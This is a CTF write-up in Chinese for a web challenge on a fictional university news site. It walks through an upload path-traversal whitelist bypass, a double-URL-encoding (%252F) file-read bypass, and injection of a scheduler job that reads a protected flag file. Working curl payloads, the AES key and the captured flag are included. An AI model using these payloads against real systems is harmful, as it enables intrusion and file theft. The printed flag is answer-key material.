# 蓝鲨大学新闻网 — Writeup

> ISCTF2026 · Web · 中等 · 出题人：wwh
> 靶机：`http://110.42.47.164:32063`

## Flag

```
ISCTF{a068bce6452ecb9702ee06af4915aba3}
```

## 一、题面与表层信息

- 首页 `/` 页脚有一行动态文字：`定时任务已执行 N 次`，N 每隔约 1 分钟递增。
- `/report` 是"我要报料"页面，图片/文字报料统一提交到：

  ```
  POST /portal/public/file/imageUploadBase64
  path=<AES加密的明文路径>&data=<AES加密的内容base64>
  ```
- 加密细节写在前端 `/portal/static/portal-crypto.js` 与 `vendor/aes.js`：
  - AES-128-ECB + PKCS7
  - key：`P0rtalUploadKey1`（base64 `UDBydGFsVXBsb2FkS2V5MQ==`）
  - 路径、内容分别加密后 base64 输出。
- 读取接口：`GET /portal/public/file/getImg?path=<明文相对路径>`。

## 二、漏洞点 1：上传路径穿越 + 校验可被绕过

上传接口解密 `path` 后，**直接拼到上传根**：

```python
fullpath = UPLOAD_ROOT + path          # UPLOAD_ROOT = /tmp/portal/uploads/
os.makedirs(os.path.dirname(fullpath), exist_ok=True)
open(fullpath, "wb").write(content)
```

而内容白名单（`validate_report_submission`）只在 `under_upload_root(path)` 为真时才执行：

```python
def under_upload_root(path):
    if path.startswith("/"): return False
    norm = posixpath.normpath(path)
    return norm != ".." and not norm.startswith("../")
```

因此只要 path 带 `../` 逃逸出上传根，白名单就被整体跳过——可写任意扩展名、任意内容到 `/tmp/portal/` 下（`../../../` 可到 `/tmp`、`/dev/shm`；`/etc` 等因非 root 且只读而 500）。

验证：

```bash
node enc.js '../../../tmp/x.sh' "$(printf X | base64 -w0)"   # 返回 code:0 success
```

## 三、漏洞点 2：getImg 的 `..` 检查在解码之前（二次 URL 解码）

```python
raw = request.args.get("path", "")
if "../" in raw: abort(403)        # 只查字面 "../"
path = unquote(raw)                # 检查之后才解码 —— 漏洞
fullpath = UPLOAD_ROOT + path
```

Werkzeug 会对查询串解码一次，服务端又 `unquote` 一次。把 `/` 写成 `%252F`：
- 客户端发送 `..%252F`
- Werkzeug 解码 → `..%2F`（不含字面 `../`，绕过 403）
- 服务端 `unquote` → `../`，实现目录穿越

于是 getImg 变成**任意文件读**（以 web 用户 uid 10001）：

```bash
# 读服务端源码
curl "$B/portal/public/file/getImg?path=..%252F..%252F..%252Fapp%252Fapp.py"
# 读 /etc/passwd 等
curl "$B/portal/public/file/getImg?path=..%252F..%252F..%252Fetc%252Fpasswd"
```

## 四、"定时任务"的机制（本题核心）

读源码与调度脚本后还原出全貌：

- `/app/app.py`：Web 主体，`UPLOAD_ROOT=/tmp/portal/uploads/`；页脚计数来自 `SCHEDULER_LOG=/tmp/portal/scheduler.log` 的行数。
- `/tmp/portal/scheduler.log` 每行：
  ```
  run 2026-11-19T09:20:08Z uid=10001 scheduler=/opt/scheduler.sh dir=/tmp/portal/scheduler.d jobs=/tmp/portal/jobs
  ```
- `/opt/scheduler.sh`：非 root 用户态调度器（平台以 uid 10001 运行，无 root crond）。它遍历 `/tmp/portal/scheduler.d/*`，语义仿照 `/etc/cron.d`：
  - 每行 6 字段：`分 时 日 月 周 用户 命令`；
  - **文件名含 `.` 的一律跳过**（对应 cron.d 忽略带点文件）；
  - 命令以当前用户（10001）执行，输出追加到 `/tmp/portal/jobs/<任务名>.out`。
- `/opt/entrypoint.sh`：flag 被写到 `/tmp/portal/.f-<16位随机hex>`（权限 0600，属主 uid 10001），随后变量被 `unset`、以 `env -i` 启动 web 与调度器，所以 environ / argv 里都没有 flag 路径。

关键点：**调度目录 `/tmp/portal/scheduler.d/` 正好落在上传接口路径穿越的可写范围内**。所谓"定时任务被人动过手脚"，就是指攻击者可以往这个目录塞任务，借调度器以 portal 用户身份执行任意命令，从而读到只有该用户能读的 flag 文件。

## 五、完整攻击链

### 1) 读源码、确认机制

```bash
B=http://110.42.47.164:32063
curl "$B/portal/public/file/getImg?path=..%252F..%252F..%252Fapp%252Fapp.py"          -o app.py
curl "$B/portal/public/file/getImg?path=..%252F..%252F..%252Fopt%252Fscheduler.sh"    -o scheduler.sh
curl "$B/portal/public/file/getImg?path=..%252F..%252F..%252Ftmp%252Fportal%252Fscheduler.log"
```

### 2) 写入定时任务（注意：只需一层 `../`，文件名不能带点）

上传根 `/tmp/portal/uploads/` → `../scheduler.d/zzz` 即 `/tmp/portal/scheduler.d/zzz`。

```bash
CMD='* * * * * root cat /tmp/portal/.f-* > /tmp/portal/uploads/flagout.txt 2>&1'
B64=$(printf '%s\n' "$CMD" | base64 -w0)
PARAMS=$(node enc.js '../scheduler.d/zzz' "$B64")
curl -X POST "$B/portal/public/file/imageUploadBase64" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data "$PARAMS"
# {"code":0,"msg":"success","path":"/tmp/portal/uploads/../scheduler.d/zzz"}
```

等一个调度周期（≤60s）后：

```bash
curl "$B/portal/public/file/getImg?path=flagout.txt"
# ISCTF{a068bce6452ecb9702ee06af4915aba3}
```

### 3) 交叉验证：直接读 flag 文件

任务执行 `ls -la /tmp/portal/` 得知 flag 文件为 `.f-6cbf71f12d7a8b6f`（0600 portal:portal）。web 进程同为 uid 10001，知道文件名后可直接双重编码读取：

```bash
curl "$B/portal/public/file/getImg?path=..%252F..%252F..%252Ftmp%252Fportal%252F.f-6cbf71f12d7a8b6f"
# ISCTF{a068bce6452ecb9702ee06af4915aba3}
```

两条路径得到完全一致的结果。

## 六、失败尝试复盘（为什么一开始打不通）

1. 早期在 `/etc/cron.d/` 写任务 → 500。平台以非 root 运行且根文件系统只读，正确落点是用户态调度目录 `/tmp/portal/scheduler.d/`。
2. 投喂 `.sh`/`.py` 到 `/tmp`、`/dev/shm`、uploads 子目录 → 无触发。因为 `scheduler.sh` 会跳过**文件名含点**的文件；且写 `../../scheduler.d/zzz` 实际落到 `/tmp/scheduler.d/`，层级错了。
3. `getImg` 看起来挡得很死：试过 `%2e%2e%2f`、`..%2f`、`....//`、双写等都不行；真正原因是服务端在**检查之后**还做了一次 `unquote`，需要用 `%252F` 双重编码 `/` 才能穿透。
4. AES-128-ECB 虽然无签名/无 nonce（理论上可块重排），但明文 path 完全可控，本题无需复杂密文攻击。

## 七、收尾

已将写入的 `/tmp/portal/scheduler.d/zzz` 覆盖为注释行 `# disabled by CTF solver`，停止后续周期执行。uploads 内遗留的 `flagout.txt`、`recon.txt` 等为无害产物。

## 附：工具脚本

- `/home/shirobana/web/enc.js`：AES 加密 path/data 生成器（node）。
- `/home/shirobana/web/app_stolen.py`：通过双重编码读取的服务端源码。
- `/home/shirobana/web/aes.js`：官方前端 AES 实现。
